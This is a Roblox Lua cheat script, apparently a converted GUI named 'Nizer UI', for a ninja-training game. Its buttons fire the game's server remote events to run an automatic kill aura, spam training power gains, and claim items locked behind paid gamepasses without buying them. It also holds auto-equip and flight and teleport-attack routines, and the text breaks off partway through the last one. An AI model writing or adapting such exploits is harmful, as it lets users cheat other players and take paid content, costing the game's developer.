--[=[
 d888b  db    db d888888b      .d888b.      db      db    db  .d8b.  
88' Y8b 88    88   `88'        VP  `8D      88      88    88 d8' `8b 
88      88    88    88            odD'      88      88    88 88ooo88 
88  ooo 88    88    88          .88'        88      88    88 88~~~88 
88. ~8~ 88b  d88   .88.        j88.         88booo. 88b  d88 88   88    @uniquadev
 Y888P  ~Y8888P' Y888888P      888888D      Y88888P ~Y8888P' YP   YP  CONVERTER 
]=]

-- Instances: 47 | Scripts: 10 | Modules: 0 | Tags: 0
local G2L = {};

-- StarterGui.Yin/Yang
G2L["1"] = Instance.new("ScreenGui", game:GetService("Players").LocalPlayer:WaitForChild("PlayerGui"));
G2L["1"]["Name"] = [[Yin/Yang]];
G2L["1"]["ZIndexBehavior"] = Enum.ZIndexBehavior.Sibling;
G2L["1"]["ResetOnSpawn"] = false;


-- StarterGui.Yin/Yang.Frame
G2L["2"] = Instance.new("Frame", G2L["1"]);
G2L["2"]["BorderSizePixel"] = 0;
G2L["2"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["2"]["Size"] = UDim2.new(0, 390, 0, 180);
G2L["2"]["Position"] = UDim2.new(0.18596, 0, 0.34253, 0);
G2L["2"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);


-- StarterGui.Yin/Yang.Frame.UICorner
G2L["3"] = Instance.new("UICorner", G2L["2"]);



-- StarterGui.Yin/Yang.Frame.UIStroke
G2L["4"] = Instance.new("UIStroke", G2L["2"]);
G2L["4"]["Thickness"] = 2;
G2L["4"]["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;


-- StarterGui.Yin/Yang.Frame.Kill Aura (Level Based)
G2L["5"] = Instance.new("TextButton", G2L["2"]);
G2L["5"]["BorderSizePixel"] = 0;
G2L["5"]["TextSize"] = 14;
G2L["5"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["5"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["5"]["FontFace"] = Font.new([[rbxasset://fonts/families/Sarpanch.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["5"]["Size"] = UDim2.new(0, 176, 0, 40);
G2L["5"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["5"]["Text"] = [[Kill Aura (Level Based)]];
G2L["5"]["Name"] = [[Kill Aura (Level Based)]];
G2L["5"]["Position"] = UDim2.new(0.03077, 0, 0.05556, 0);


-- StarterGui.Yin/Yang.Frame.Kill Aura (Level Based).UIStroke
G2L["6"] = Instance.new("UIStroke", G2L["5"]);
G2L["6"]["Thickness"] = 2;
G2L["6"]["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;


-- StarterGui.Yin/Yang.Frame.Kill Aura (Level Based).UICorner
G2L["7"] = Instance.new("UICorner", G2L["5"]);



-- StarterGui.Yin/Yang.Frame.Kill Aura (Level Based).LocalScript
G2L["8"] = Instance.new("LocalScript", G2L["5"]);



-- StarterGui.Yin/Yang.Frame.Auto Train
G2L["9"] = Instance.new("TextButton", G2L["2"]);
G2L["9"]["BorderSizePixel"] = 0;
G2L["9"]["TextSize"] = 14;
G2L["9"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["9"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["9"]["FontFace"] = Font.new([[rbxasset://fonts/families/Sarpanch.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["9"]["Size"] = UDim2.new(0, 176, 0, 40);
G2L["9"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["9"]["Text"] = [[Auto Train]];
G2L["9"]["Name"] = [[Auto Train]];
G2L["9"]["Position"] = UDim2.new(0.51608, 0, 0.05556, 0);


-- StarterGui.Yin/Yang.Frame.Auto Train.UIStroke
G2L["a"] = Instance.new("UIStroke", G2L["9"]);
G2L["a"]["Thickness"] = 2;
G2L["a"]["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;


-- StarterGui.Yin/Yang.Frame.Auto Train.UICorner
G2L["b"] = Instance.new("UICorner", G2L["9"]);



-- StarterGui.Yin/Yang.Frame.Auto Train.LocalScript
G2L["c"] = Instance.new("LocalScript", G2L["9"]);



-- StarterGui.Yin/Yang.Frame.Gamepasses
G2L["d"] = Instance.new("ScrollingFrame", G2L["2"]);
G2L["d"]["Active"] = true;
G2L["d"]["BorderSizePixel"] = 0;
G2L["d"]["Name"] = [[Gamepasses]];
G2L["d"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["d"]["Size"] = UDim2.new(0, 190, 0, 130);
G2L["d"]["ScrollBarImageColor3"] = Color3.fromRGB(0, 0, 0);
G2L["d"]["Position"] = UDim2.new(1.04103, 0, 0.27778, 0);
G2L["d"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["d"]["ScrollBarThickness"] = 5;


-- StarterGui.Yin/Yang.Frame.Gamepasses.UIStroke
G2L["e"] = Instance.new("UIStroke", G2L["d"]);
G2L["e"]["Thickness"] = 2;
G2L["e"]["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;


-- StarterGui.Yin/Yang.Frame.Gamepasses.UICorner
G2L["f"] = Instance.new("UICorner", G2L["d"]);



-- StarterGui.Yin/Yang.Frame.Gamepasses.LocalScript
G2L["10"] = Instance.new("LocalScript", G2L["d"]);



-- StarterGui.Yin/Yang.Frame.Gamepasses
G2L["11"] = Instance.new("TextLabel", G2L["2"]);
G2L["11"]["BorderSizePixel"] = 0;
G2L["11"]["TextSize"] = 14;
G2L["11"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["11"]["FontFace"] = Font.new([[rbxasset://fonts/families/Sarpanch.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["11"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["11"]["Size"] = UDim2.new(0, 190, 0, 40);
G2L["11"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["11"]["Text"] = [[Gamepasses]];
G2L["11"]["Name"] = [[Gamepasses]];
G2L["11"]["Position"] = UDim2.new(1.04103, 0, 0, 0);


-- StarterGui.Yin/Yang.Frame.Gamepasses.UIStroke
G2L["12"] = Instance.new("UIStroke", G2L["11"]);
G2L["12"]["Thickness"] = 2;
G2L["12"]["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;


-- StarterGui.Yin/Yang.Frame.Gamepasses.UICorner
G2L["13"] = Instance.new("UICorner", G2L["11"]);



-- StarterGui.Yin/Yang.Frame.Ninjutsu Display
G2L["14"] = Instance.new("TextLabel", G2L["2"]);
G2L["14"]["BorderSizePixel"] = 0;
G2L["14"]["TextSize"] = 14;
G2L["14"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["14"]["FontFace"] = Font.new([[rbxasset://fonts/families/Sarpanch.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["14"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["14"]["Size"] = UDim2.new(0, 228, 0, 26);
G2L["14"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["14"]["Name"] = [[Ninjutsu Display]];
G2L["14"]["Position"] = UDim2.new(0.38205, 0, 0.62222, 0);


-- StarterGui.Yin/Yang.Frame.Ninjutsu Display.UIStroke
G2L["15"] = Instance.new("UIStroke", G2L["14"]);
G2L["15"]["Thickness"] = 2;
G2L["15"]["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;


-- StarterGui.Yin/Yang.Frame.Ninjutsu Display.UICorner
G2L["16"] = Instance.new("UICorner", G2L["14"]);



-- StarterGui.Yin/Yang.Frame.Ninjutsu Display.LocalScript
G2L["17"] = Instance.new("LocalScript", G2L["14"]);



-- StarterGui.Yin/Yang.Frame.Reputation Display
G2L["18"] = Instance.new("TextLabel", G2L["2"]);
G2L["18"]["BorderSizePixel"] = 0;
G2L["18"]["TextSize"] = 14;
G2L["18"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["18"]["FontFace"] = Font.new([[rbxasset://fonts/families/Sarpanch.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["18"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["18"]["Size"] = UDim2.new(0, 228, 0, 26);
G2L["18"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["18"]["Name"] = [[Reputation Display]];
G2L["18"]["Position"] = UDim2.new(0.38205, 0, 0.8197, 0);


-- StarterGui.Yin/Yang.Frame.Reputation Display.UIStroke
G2L["19"] = Instance.new("UIStroke", G2L["18"]);
G2L["19"]["Thickness"] = 2;
G2L["19"]["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;


-- StarterGui.Yin/Yang.Frame.Reputation Display.UICorner
G2L["1a"] = Instance.new("UICorner", G2L["18"]);



-- StarterGui.Yin/Yang.Frame.Reputation Display.LocalScript
G2L["1b"] = Instance.new("LocalScript", G2L["18"]);



-- StarterGui.Yin/Yang.Frame.Ninjutsu
G2L["1c"] = Instance.new("TextLabel", G2L["2"]);
G2L["1c"]["BorderSizePixel"] = 0;
G2L["1c"]["TextSize"] = 14;
G2L["1c"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["1c"]["FontFace"] = Font.new([[rbxasset://fonts/families/Sarpanch.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["1c"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["1c"]["Size"] = UDim2.new(0, 126, 0, 26);
G2L["1c"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["1c"]["Text"] = [[Ninjutsu]];
G2L["1c"]["Name"] = [[Ninjutsu]];
G2L["1c"]["Position"] = UDim2.new(0.03077, 0, 0.62222, 0);


-- StarterGui.Yin/Yang.Frame.Ninjutsu.UIStroke
G2L["1d"] = Instance.new("UIStroke", G2L["1c"]);
G2L["1d"]["Thickness"] = 2;
G2L["1d"]["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;


-- StarterGui.Yin/Yang.Frame.Ninjutsu.UICorner
G2L["1e"] = Instance.new("UICorner", G2L["1c"]);



-- StarterGui.Yin/Yang.Frame.Reputation
G2L["1f"] = Instance.new("TextLabel", G2L["2"]);
G2L["1f"]["BorderSizePixel"] = 0;
G2L["1f"]["TextSize"] = 14;
G2L["1f"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["1f"]["FontFace"] = Font.new([[rbxasset://fonts/families/Sarpanch.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["1f"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["1f"]["Size"] = UDim2.new(0, 126, 0, 26);
G2L["1f"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["1f"]["Text"] = [[Reputation]];
G2L["1f"]["Name"] = [[Reputation]];
G2L["1f"]["Position"] = UDim2.new(0.03077, 0, 0.8197, 0);


-- StarterGui.Yin/Yang.Frame.Reputation.UIStroke
G2L["20"] = Instance.new("UIStroke", G2L["1f"]);
G2L["20"]["Thickness"] = 2;
G2L["20"]["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;


-- StarterGui.Yin/Yang.Frame.Reputation.UICorner
G2L["21"] = Instance.new("UICorner", G2L["1f"]);



-- StarterGui.Yin/Yang.Frame.Nizer UI
G2L["22"] = Instance.new("TextLabel", G2L["2"]);
G2L["22"]["BorderSizePixel"] = 0;
G2L["22"]["TextSize"] = 30;
G2L["22"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["22"]["FontFace"] = Font.new([[rbxasset://fonts/families/Sarpanch.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["22"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["22"]["Size"] = UDim2.new(0, 596, 0, 50);
G2L["22"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["22"]["Text"] = [[Nizer UI]];
G2L["22"]["Name"] = [[Nizer UI]];
G2L["22"]["Position"] = UDim2.new(0, 0, -0.31111, 0);


-- StarterGui.Yin/Yang.Frame.Nizer UI.UICorner
G2L["23"] = Instance.new("UICorner", G2L["22"]);



-- StarterGui.Yin/Yang.Frame.Nizer UI.UIStroke
G2L["24"] = Instance.new("UIStroke", G2L["22"]);
G2L["24"]["Thickness"] = 2;
G2L["24"]["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;


-- StarterGui.Yin/Yang.Frame.Nizer UI.LocalScript
G2L["25"] = Instance.new("LocalScript", G2L["22"]);



-- StarterGui.Yin/Yang.Frame.Auto Equip
G2L["26"] = Instance.new("TextButton", G2L["2"]);
G2L["26"]["BorderSizePixel"] = 0;
G2L["26"]["TextSize"] = 14;
G2L["26"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["26"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["26"]["FontFace"] = Font.new([[rbxasset://fonts/families/Sarpanch.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["26"]["Size"] = UDim2.new(0, 176, 0, 40);
G2L["26"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["26"]["Text"] = [[Auto Equip]];
G2L["26"]["Name"] = [[Auto Equip]];
G2L["26"]["Position"] = UDim2.new(0.51608, 0, 0.32778, 0);


-- StarterGui.Yin/Yang.Frame.Auto Equip.UIStroke
G2L["27"] = Instance.new("UIStroke", G2L["26"]);
G2L["27"]["Thickness"] = 2;
G2L["27"]["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;


-- StarterGui.Yin/Yang.Frame.Auto Equip.UICorner
G2L["28"] = Instance.new("UICorner", G2L["26"]);



-- StarterGui.Yin/Yang.Frame.Auto Equip.LocalScript
G2L["29"] = Instance.new("LocalScript", G2L["26"]);



-- StarterGui.Yin/Yang.Frame.Safe
G2L["2a"] = Instance.new("TextButton", G2L["2"]);
G2L["2a"]["BorderSizePixel"] = 0;
G2L["2a"]["TextSize"] = 14;
G2L["2a"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["2a"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["2a"]["FontFace"] = Font.new([[rbxasset://fonts/families/Sarpanch.json]], Enum.FontWeight.Bold, Enum.FontStyle.Normal);
G2L["2a"]["Size"] = UDim2.new(0, 176, 0, 40);
G2L["2a"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["2a"]["Text"] = [[Safe]];
G2L["2a"]["Name"] = [[Safe]];
G2L["2a"]["Position"] = UDim2.new(0.0289, 0, 0.32778, 0);


-- StarterGui.Yin/Yang.Frame.Safe.UIStroke
G2L["2b"] = Instance.new("UIStroke", G2L["2a"]);
G2L["2b"]["Thickness"] = 2;
G2L["2b"]["ApplyStrokeMode"] = Enum.ApplyStrokeMode.Border;


-- StarterGui.Yin/Yang.Frame.Safe.UICorner
G2L["2c"] = Instance.new("UICorner", G2L["2a"]);



-- StarterGui.Yin/Yang.Frame.Safe.LocalScript
G2L["2d"] = Instance.new("LocalScript", G2L["2a"]);



-- StarterGui.Yin/Yang.LocalScript
G2L["2e"] = Instance.new("LocalScript", G2L["1"]);



-- StarterGui.Yin/Yang.LocalScript
G2L["2f"] = Instance.new("LocalScript", G2L["1"]);



-- StarterGui.Yin/Yang.Frame.Kill Aura (Level Based).LocalScript
local function C_8()
local script = G2L["8"];
	local Players = game:GetService("Players")
	local LocalPlayer = Players.LocalPlayer
	local Button = script.Parent
	local IsRunning = false
	
	task.spawn(function()
		while true do
			if IsRunning then
				local Char = LocalPlayer.Character
				local Root = Char and Char:FindFirstChild("HumanoidRootPart")
				if Char and Root then
					local Weapon = Char:FindFirstChild("Shuriken") or Char:FindFirstChild("Kunai") or LocalPlayer.Backpack:FindFirstChild("Shuriken") or LocalPlayer.Backpack:FindFirstChild("Kunai")
					if Weapon then
						if Weapon.Parent == LocalPlayer.Backpack then
							Weapon.Parent = Char
						end
						local HitEvent = Weapon:FindFirstChild("HitEvent")
						if HitEvent then
							HitEvent:FireServer(Root.Position + Vector3.new(0, 15, 0))
						end
					end
				end
			end
			task.wait()
		end
	end)
	
	Button.MouseButton1Click:Connect(function()
		IsRunning = not IsRunning
		if IsRunning then
			Button.BackgroundColor3 = Color3.fromRGB(85, 255, 127)
			Button.TextColor3 = Color3.new(0, 0, 0)
		else
			Button.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
			Button.TextColor3 = Color3.new(0, 0, 0)
		end
	end)
	
	Button.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	Button.TextColor3 = Color3.new(0, 0, 0)
end;
task.spawn(C_8);
-- StarterGui.Yin/Yang.Frame.Auto Train.LocalScript
local function C_c()
local script = G2L["c"];
	local ReplicatedStorage = game:GetService("ReplicatedStorage")
	local Players = game:GetService("Players")
	local LocalPlayer = Players.LocalPlayer
	local Button = script.Parent
	local Running = false
	
	Button.MouseButton1Click:Connect(function()
		Running = not Running
		if Running then
			Button.BackgroundColor3 = Color3.fromRGB(0, 255, 0)
			task.spawn(function()
				local currentAmount = 9
				while Running do
					pcall(function()
						local Char = LocalPlayer.Character
						if Char and Char:FindFirstChild("Train") then
							ReplicatedStorage.RemoteEvent.AddPowerEvent:FireServer("FromTraining", currentAmount)
							currentAmount = (currentAmount == 9 and 10 or 9)
						end
					end)
					task.wait(0.7)
				end
			end)
		else
			Button.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		end
	end)
end;
task.spawn(C_c);
-- StarterGui.Yin/Yang.Frame.Gamepasses.LocalScript
local function C_10()
local script = G2L["10"];
	local ReplicatedStorage = game:GetService("ReplicatedStorage")
	local ScrollingFrame = script.Parent
	
	-- // 1. ITEM CONFIGURATION //
	local ItemList = {
		-- Existing Items
		{ DisplayName = "Get Unicorn Sword", 		Pass = "RainbowPass", 	Item = "UnicornSword" },
		{ DisplayName = "Get Rainbow Shuriken", 	Pass = "RainbowPass", 	Item = "MetallicThrowingKnives" },
		{ DisplayName = "Get Pizza Sword", 			Pass = "PizzaPass", 	Item = "PizzaSword" },
		{ DisplayName = "Get Pizza Kunai", 			Pass = "PizzaPass", 	Item = "PizzaKunai" },
		{ DisplayName = "Get Bone Scythe", 			Pass = "VipPass", 		Item = "BoneScythe" },
		{ DisplayName = "Get Singularity Scythe", 	Pass = "VipPass", 		Item = "ScytheOfSingularity" },
		{ DisplayName = "Get Grim Axe", 			Pass = "VipPass", 		Item = "GrimAxe" },
		{ DisplayName = "Get BatWing Scythe", 		Pass = "VipPass", 		Item = "BatWingScythe" },
		{ DisplayName = "Get Chakra Base", 			Pass = "VipPass", 		Item = "Chakra" },
		{ DisplayName = "Get Big Bug Net", 			Pass = "FunnySwordPass", Item = "BigBugNet" },
		{ DisplayName = "Get Nail Board", 			Pass = "FunnySwordPass", Item = "BoardWithANailInIt" },
		{ DisplayName = "Get Dual Plungers", 		Pass = "FunnySwordPass", Item = "DualPlungers" },
		{ DisplayName = "Get Frying Pan", 			Pass = "FunnySwordPass", Item = "Frying Pan" },
		{ DisplayName = "Get Guitar Sword", 		Pass = "FunnySwordPass", Item = "GuitarSword" },
		{ DisplayName = "Get Mackerel", 			Pass = "FunnySwordPass", Item = "Mackerel" },
		{ DisplayName = "Get Spring Cutlass", 		Pass = "FunnySwordPass", Item = "SpringtimeCutlass" },
		{ DisplayName = "Get Stop Sign Axe", 		Pass = "FunnySwordPass", Item = "StopSignAxe" },
		{ DisplayName = "Get Summer Sword", 		Pass = "FunnySwordPass", Item = "SummerSword" },
		{ DisplayName = "Get Boomerang", 			Pass = "FunnyThrowPass", Item = "BoomerangDagger" },
		{ DisplayName = "Get Darkage Kunai", 		Pass = "FunnyThrowPass", Item = "DarkageKunai" },
		{ DisplayName = "Get Flower Star 1", 		Pass = "FunnyThrowPass", Item = "FlowerStar1" },
		{ DisplayName = "Get Flower Star 2", 		Pass = "FunnyThrowPass", Item = "FlowerStar2" },
		{ DisplayName = "Get Flower Star 3", 		Pass = "FunnyThrowPass", Item = "FlowerStar3" },
		{ DisplayName = "Get Ghost Dagger", 		Pass = "FunnyThrowPass", Item = "GhostDagger" },
		{ DisplayName = "Get Grab Bag", 			Pass = "FunnyThrowPass", Item = "GrabBag" },
		{ DisplayName = "Get Octopus Cannon", 		Pass = "FunnyThrowPass", Item = "OctopusCannon" },
		{ DisplayName = "Get Starfish", 			Pass = "FunnyThrowPass", Item = "StarfishShuriken" },
		{ DisplayName = "Get Donuts", 				Pass = "FunnyThrowPass", Item = "ThrowingDonuts" },
		{ DisplayName = "Get War Rock", 			Pass = "FunnyThrowPass", Item = "WarRock" }
	}
	
	-- // 2. SETUP LAYOUT //
	local UIListLayout = ScrollingFrame:FindFirstChildOfClass("UIListLayout") or Instance.new("UIListLayout")
	UIListLayout.Parent = ScrollingFrame
	UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
	UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
	UIListLayout.Padding = UDim.new(0, 10)
	
	local UIPadding = ScrollingFrame:FindFirstChildOfClass("UIPadding") or Instance.new("UIPadding")
	UIPadding.Parent = ScrollingFrame
	UIPadding.PaddingTop = UDim.new(0, 10)
	UIPadding.PaddingBottom = UDim.new(0, 10)
	UIPadding.PaddingLeft = UDim.new(0, 10)
	UIPadding.PaddingRight = UDim.new(0, 10)
	
	-- // 3. FUNCTION TO CREATE BUTTON //
	local function CreateItemButton(data)
		local Button = Instance.new("TextButton")
		Button.Name = data.Item
		Button.Parent = ScrollingFrame
		Button.Size = UDim2.new(1, 0, 0, 40)
	
		-- STYLING
		Button.BackgroundColor3 = Color3.fromRGB(255, 255, 255) 
		Button.Text = data.DisplayName
		Button.TextColor3 = Color3.fromRGB(0, 0, 0)
		Button.TextSize = 16
		Button.AutoButtonColor = true
	
		-- FONT FACE (Bold Sarpanch)
		local fontFamily = Font.fromEnum(Enum.Font.Sarpanch).Family
		Button.FontFace = Font.new(fontFamily, Enum.FontWeight.Bold)
	
		-- UICorner
		local UICorner = Instance.new("UICorner")
		UICorner.CornerRadius = UDim.new(0, 6)
		UICorner.Parent = Button
	
		-- UIStroke (Black Border)
		local UIStroke = Instance.new("UIStroke")
		UIStroke.Parent = Button
		UIStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
		UIStroke.Color = Color3.fromRGB(0, 0, 0)
		UIStroke.Thickness = 2 
	
		-- // INTERACTIVITY //
		Button.MouseButton1Click:Connect(function()
			local RemoteEvent = ReplicatedStorage:FindFirstChild("RemoteEvent")
			if RemoteEvent then
				local GiveItemEvent = RemoteEvent:FindFirstChild("GiveItemEvent")
				if GiveItemEvent then
					GiveItemEvent:FireServer(data.Pass, data.Item)
					print("Attempted to give: " .. data.Item .. " [" .. data.Pass .. "]")
				end
			end
		end)
	end
	
	-- // 4. GENERATE BUTTONS //
	task.spawn(function()
		-- Clear existing buttons
		for _, child in pairs(ScrollingFrame:GetChildren()) do
			if child:IsA("TextButton") then child:Destroy() end
		end
	
		-- Create buttons
		for _, itemData in ipairs(ItemList) do
			CreateItemButton(itemData)
		end
	
		-- Update Scroll Height
		ScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, UIListLayout.AbsoluteContentSize.Y + 20)
	end)
end;
task.spawn(C_10);
-- StarterGui.Yin/Yang.Frame.Ninjutsu Display.LocalScript
local function C_17()
local script = G2L["17"];
	local Players = game:GetService("Players")
	local LocalPlayer = Players.LocalPlayer
	local Label = script.Parent
	
	-- // 1. WAIT FOR STATS //
	local leaderstats = LocalPlayer:WaitForChild("leaderstats")
	local NinjutsuStat = leaderstats:WaitForChild("Ninjutsu")
	
	-- // 2. FORMATTING FUNCTION //
	-- Adds commas (e.g. 1000000 -> 1,000,000)
	local function Format(value)
		return tostring(value):reverse():gsub("%d%d%d", "%1,"):reverse():gsub("^,", "")
	end
	
	-- // 3. UPDATE LABEL //
	local function Update()
		Label.Text = Format(NinjutsuStat.Value)
	end
	
	-- // 4. CONNECTIONS //
	Update() -- Run once immediately
	NinjutsuStat:GetPropertyChangedSignal("Value"):Connect(Update) -- Update when it changes
end;
task.spawn(C_17);
-- StarterGui.Yin/Yang.Frame.Reputation Display.LocalScript
local function C_1b()
local script = G2L["1b"];
	local Players = game:GetService("Players")
	local LocalPlayer = Players.LocalPlayer
	local Label = script.Parent
	
	-- // 1. WAIT FOR STATS //
	local leaderstats = LocalPlayer:WaitForChild("leaderstats")
	local ReputationStat = leaderstats:WaitForChild("Reputation")
	
	-- // 2. FORMATTING FUNCTION //
	-- Adds commas (e.g. 1000000 -> 1,000,000)
	local function Format(value)
		return tostring(value):reverse():gsub("%d%d%d", "%1,"):reverse():gsub("^,", "")
	end
	
	-- // 3. UPDATE LABEL //
	local function Update()
		Label.Text = Format(ReputationStat.Value)
	end
	
	-- // 4. CONNECTIONS //
	Update() -- Run once immediately
	ReputationStat:GetPropertyChangedSignal("Value"):Connect(Update) -- Update when it changes
end;
task.spawn(C_1b);
-- StarterGui.Yin/Yang.Frame.Nizer UI.LocalScript
local function C_25()
local script = G2L["25"];
	local UserInputService = game:GetService("UserInputService")
	local TweenService = game:GetService("TweenService")
	
	-- References
	local Label = script.Parent -- The Label (The handle you click to drag)
	local MainFrame = Label.Parent -- The Frame (The whole UI that moves)
	
	local dragging = false
	local dragInput = nil
	local dragStart = nil
	local startPos = nil
	
	-- Configuration for smoothness
	local dragSpeed = 0.05 -- Lower is faster/snappier, Higher is smoother/slower lag
	local tweenInfo = TweenInfo.new(dragSpeed, Enum.EasingStyle.Sine, Enum.EasingDirection.Out)
	
	-- // 1. UPDATE POSITION FUNCTION //
	local function update(input)
		local delta = input.Position - dragStart
	
		-- Calculate the new position for the MAIN FRAME
		local targetPosition = UDim2.new(
			startPos.X.Scale, 
			startPos.X.Offset + delta.X, 
			startPos.Y.Scale, 
			startPos.Y.Offset + delta.Y
		)
	
		-- Tween the MainFrame, not the Label
		local tween = TweenService:Create(MainFrame, tweenInfo, {Position = targetPosition})
		tween:Play()
	end
	
	-- // 2. START DRAGGING (Listens to the Label) //
	Label.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			dragging = true
			dragStart = input.Position
	
			-- Capture the starting position of the MAIN FRAME
			startPos = MainFrame.Position
	
			-- Track when the click/touch ends
			input.Changed:Connect(function()
				if input.UserInputState == Enum.UserInputState.End then
					dragging = false
				end
			end)
		end
	end)
	
	-- // 3. TRACK INPUT CHANGED (MOUSE MOVED INSIDE LABEL) //
	Label.InputChanged:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
			dragInput = input
		end
	end)
	
	-- // 4. HANDLE MOVEMENT (GLOBAL) //
	UserInputService.InputChanged:Connect(function(input)
		if input == dragInput and dragging then
			update(input)
		end
	end)
end;
task.spawn(C_25);
-- StarterGui.Yin/Yang.Frame.Auto Equip.LocalScript
local function C_29()
local script = G2L["29"];
	local Players = game:GetService("Players")
	local RunService = game:GetService("RunService")
	
	local player = Players.LocalPlayer
	local button = script.Parent
	
	-- SETTINGS
	local ITEM_NAME = "Train" -- Name of the item
	local COLOR_DISABLED = Color3.new(1, 1, 1) -- White
	local COLOR_ENABLED = Color3.fromRGB(0, 255, 0) -- Real Green
	
	-- VARIABLES
	local isEnabled = false
	local loopConnection = nil
	
	-- Set initial background color
	button.BackgroundColor3 = COLOR_DISABLED
	
	-- Function: Pure Auto Equip only
	local function autoEquip()
		local character = player.Character
		local backpack = player.Backpack
	
		if not character or not backpack then return end
	
		-- Look for the item in the backpack (unequipped)
		local tool = backpack:FindFirstChild(ITEM_NAME)
	
		if tool then
			-- Move the tool to the character (Manual Equip)
			tool.Parent = character
		end
	end
	
	-- Button Click Event
	button.MouseButton1Click:Connect(function()
		isEnabled = not isEnabled -- Toggle Switch
	
		if isEnabled then
			-- TURNED ON
			button.BackgroundColor3 = COLOR_ENABLED
	
			-- Start the loop
			loopConnection = RunService.Heartbeat:Connect(autoEquip)
		else
			-- TURNED OFF
			button.BackgroundColor3 = COLOR_DISABLED
	
			-- Stop the loop
			if loopConnection then
				loopConnection:Disconnect()
				loopConnection = nil
			end
		end
	end)
end;
task.spawn(C_29);
-- StarterGui.Yin/Yang.Frame.Safe.LocalScript
local function C_2d()
local script = G2L["2d"];
	local button = script.Parent
	local player = game.Players.LocalPlayer
	local mouse = player:GetMouse()
	local uis = game:GetService("UserInputService")
	local rs = game:GetService("RunService")
	local camera = workspace.CurrentCamera
	
	local character = player.Character or player.CharacterAdded:Wait()
	local hrp = character:WaitForChild("HumanoidRootPart")
	local humanoid = character:WaitForChild("Humanoid")
	
	-- // VARIABLES // --
	local on = false
	local isAttacking = false -- Debounce to prevent glitching
	local originalCFrame
	local sphere
	local platform
	local holdingBV -- Variable to hold the physics constraint
	local flightConnection
	
	-- Flight Physics Variables
	local ctrl = {f = 0, b = 0, l = 0, r = 0}
	local lastctrl = {f = 0, b = 0, l = 0, r = 0}
	local speed = 0
	local maxspeed = 50 
	
	-- // INPUT HANDLING // --
	uis.InputBegan:Connect(function(input, processed)
		-- Movement Keys
		if not processed then
			if input.KeyCode == Enum.KeyCode.W then ctrl.f = 1
			elseif input.KeyCode == Enum.KeyCode.S then ctrl.b = -1
			elseif input.KeyCode == Enum.KeyCode.A then ctrl.l = -1
			elseif input.KeyCode == Enum.KeyCode.D then ctrl.r = 1
			end
		end
	
		-- >>> ATTACK LOGIC (Teleport to Sphere -> Wait 0.1 -> Return) <<<
		if input.UserInputType == Enum.UserInputType.MouseButton1 then
			if on and not isAttacking and sphere and platform then
				-- Check for specific tools
				local tool = character:FindFirstChildOfClass("Tool")
